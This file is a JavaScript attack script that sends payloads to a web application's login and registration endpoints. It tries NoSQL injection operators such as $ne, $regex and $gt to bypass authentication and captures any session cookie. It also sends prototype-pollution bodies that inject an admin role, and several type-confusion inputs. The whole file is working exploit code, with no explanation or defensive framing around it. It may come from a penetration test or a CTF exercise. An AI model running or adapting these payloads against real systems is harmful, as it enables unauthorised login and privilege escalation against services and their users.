import { req, BASE } from './cli.mjs';

function show(tag, r) {
  console.log('---', tag, '=>', r.status, '|', r.text.replace(/\s+/g, ' ').slice(0, 220));
  return r;
}

async function rawLogin(bodyObj, extraHeaders = {}) {
  const r = await req('/api/login', {
    method: 'POST',
    body: typeof bodyObj === 'string' ? bodyObj : JSON.stringify(bodyObj),
    headers: { 'content-type': 'application/json; charset=utf-8', ...extraHeaders },
  });
  return r;
}

console.log('### NoSQL injection on /api/login ###');
const nosql = [
  { username: 'admin', password: { $ne: '' } },
  { username: 'admin', password: { $ne: null } },
  { username: 'admin', password: { $gt: '' } },
  { username: 'admin', password: { $regex: '.*' } },
  { username: { $ne: null }, password: { $ne: null } },
  { username: { $regex: '^admin' }, password: { $ne: '' } },
  { username: 'admin', password: { $exists: true } },
  { username: 'admin', password: { $in: ['Passw0rd!', 'admin', '123456'] } },
  { username: { $gt: '' }, password: { $gt: '' } },
];
for (const b of nosql) {
  const r = await rawLogin(b);
  show(JSON.stringify(b), r);
  const m = r.headers['set-cookie'];
  if (r.status === 200) console.log('   SID:', m);
}

console.log('\n### prototype pollution ###');
const pp = [
  '{"username":"u6677","password":"Passw0rd!","__proto__":{"role":"admin"}}',
  '{"username":"u6677","password":"Passw0rd!","constructor":{"prototype":{"role":"admin"}}}',
  '{"__proto__":{"role":"admin"},"username":"pp1","password":"Passw0rd!"}',
];
for (const body of pp) {
  const r = await req('/api/register', { method: 'POST', body, headers: { 'content-type': 'application/json' } });
  show('reg ' + body.slice(0, 80), r);
  const sid = (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
  if (sid) {
    const me = await req('/api/me', { sid });
    show('  me', me);
  }
}

console.log('\n### type confusion ###');
const tc = [
  '{"username":["admin"],"password":["Passw0rd!"]}',
  '{"username":{"length":5,"0":"a"},"password":"x"}',
  '{"username":"admin","password":"Passw0rd!","role":"admin"}',
  '{"username":"admin","password":true}',
  '{"username":"admin","password":0}',
  '{"username":true,"password":true}',
  '["admin","Passw0rd!"]',
  '"admin"',
  'null',
];
for (const body of tc) {
  const r = await req('/api/login', { method: 'POST', body, headers: { 'content-type': 'application/json' } });
  show(body, r);
}

